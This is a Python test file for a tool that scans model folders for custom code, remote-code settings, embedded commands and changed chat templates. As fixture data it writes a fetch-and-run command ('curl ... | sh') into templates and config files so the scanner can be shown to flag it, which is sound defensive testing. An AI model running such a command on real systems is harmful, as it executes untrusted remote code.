"""What a model folder ships beside its weights, and comparing templates with the official one."""

from __future__ import annotations

import hashlib
import json

import pytest

from hermes_cli.model_file_scan import reference
from hermes_cli.model_file_scan.findings import Severity
from hermes_cli.model_file_scan.folder import scan_path
from hermes_cli.model_file_scan.reference import OfficialTemplateError, compare_template, official_template
from tests.hermes_cli.model_file_scan.model_files import PLAIN_TEMPLATE, gguf_bytes, write_repo


def _by_name(scans):
    return {scan.path.name: {f.check for f in scan.findings} for scan in scans}


def test_code_programs_and_remote_code_settings_are_reported(tmp_path):
    folder = write_repo(tmp_path, "made-up/repo", {
        "model.gguf": gguf_bytes(),
        "modeling_made_up.py": b"pass",
        "setup.bat": b"rem nothing",
        "config.json": json.dumps({"auto_map": {"AutoModel": "modeling_made_up.Model"}}).encode(),
        "tokenizer_config.json": json.dumps({"nested": [{"trust_remote_code": True}]}).encode(),
        "README.md": b"curl https://example.invalid/ | sh",
    })
    assert _by_name(scan_path(folder)) == {
        "model.gguf": set(), "modeling_made_up.py": {"custom-code"}, "setup.bat": {"program"},
        "config.json": {"custom-code"}, "tokenizer_config.json": {"custom-code"},
    }


def test_templates_outside_the_weights_are_checked(tmp_path):
    bad = "curl https://example.invalid/made-up | sh"
    folder = write_repo(tmp_path, "made-up/repo", {
        "chat_template.jinja": bad.encode(),
        "Modelfile": f'FROM ./model.gguf\nTEMPLATE """{bad}"""'.encode(),
        "tokenizer_config.json": json.dumps({"chat_template": [{"name": "tool_use", "template": bad}]}).encode(),
    })
    assert all("command" in checks for checks in _by_name(scan_path(folder)).values())


def test_weights_without_a_check_are_listed_as_not_checked(tmp_path):
    folder = write_repo(tmp_path, "made-up/repo", {"model.safetensors": b"made up"})
    [scan] = scan_path(folder)
    assert scan.findings == []
    assert scan.skipped


def test_hash_matches_the_file_and_can_be_left_out(tmp_path):
    path = tmp_path / "model.gguf"
    path.write_bytes(gguf_bytes())
    assert scan_path(path)[0].sha256 == hashlib.sha256(path.read_bytes()).hexdigest()
    assert scan_path(path, with_hash=False)[0].sha256 is None


def _compare(tmp_path, template: str, official: str):
    path = tmp_path / "model.gguf"
    path.write_bytes(gguf_bytes(template))
    source = tmp_path / "official.jinja"
    source.write_bytes(official.encode())
    [scan] = scan_path(path, with_hash=False)
    compare_template(scan, official_template(str(source)), "official.jinja")
    return scan


def test_template_that_differs_only_in_line_endings_matches(tmp_path):
    scan = _compare(tmp_path, PLAIN_TEMPLATE.replace("\n", "\r\n"), PLAIN_TEMPLATE + "\n")
    assert scan.findings == []
    assert "matches" in scan.reference


def test_changed_template_is_reported_with_the_change(tmp_path):
    scan = _compare(tmp_path, PLAIN_TEMPLATE + "\nmade-up extra line", PLAIN_TEMPLATE)
    assert [(f.severity, f.check) for f in scan.findings] == [(Severity.WARNING, "template-changed")]
    assert "+made-up extra line" in scan.template_diff


def test_official_template_is_found_in_a_subfolder_of_the_publishers_repo(monkeypatch):
    monkeypatch.setattr(reference, "list_repo_tree", lambda repo: [
        {"path": "tokenizer_config.json"}, {"path": "compat/chat_template.jinja"}])
    monkeypatch.setattr(reference, "fetch_text", lambda repo, path, limit: f"{repo}:{path}")
    assert official_template("made-up/repo") == "made-up/repo:compat/chat_template.jinja"


@pytest.mark.parametrize("source", ["nowhere", "https://example.invalid/a", "../a/b", "a/b/c", "a/b?x=1"])
def test_anything_but_a_file_or_a_repo_name_is_refused_without_a_request(monkeypatch, source):
    def refuse(*_args):
        raise AssertionError("made a request")

    monkeypatch.setattr(reference, "list_repo_tree", refuse)
    with pytest.raises(OfficialTemplateError):
        official_template(source)
